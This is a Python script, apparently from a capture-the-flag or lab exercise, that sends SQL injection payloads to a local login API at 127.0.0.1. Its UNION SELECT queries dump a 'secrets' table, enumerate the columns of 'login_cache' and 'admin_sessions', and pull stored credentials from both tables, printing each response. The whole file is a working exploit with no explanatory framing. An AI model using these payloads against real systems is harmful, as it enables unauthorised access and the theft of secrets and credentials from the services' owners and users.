import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

queries = [
    # Secrets table
    ("test", "' UNION SELECT (SELECT group_concat(name||'='||value, ' | ') FROM secrets)--", "secrets-data"),
    # login_cache
    ("test", "' UNION SELECT (SELECT group_concat(name, ';') FROM pragma_table_info('login_cache'))--", "login-cache-cols"),
    ("test", "' UNION SELECT (SELECT group_concat(user||':'||name||'='||result, ' | ') FROM login_cache)--", "login-cache-data"),
    # admin_sessions
    ("test", "' UNION SELECT (SELECT group_concat(name, ';') FROM pragma_table_info('admin_sessions'))--", "admin-cols"),
    ("test", "' UNION SELECT (SELECT group_concat(slot1||','||slot2||','||credential, ' | ') FROM admin_sessions)--", "admin-data"),
]

for u, n, desc in queries:
    url = f"{base}/api/login?user={quote(u)}&name={quote(n)}"
    try:
        req = urllib.request.urlopen(url, timeout=5)
        body = req.read().decode()
        print(f"[{desc:30s}] body={body!r}")
    except Exception as e:
        print(f"[{desc:30s}] ERROR: {e}")

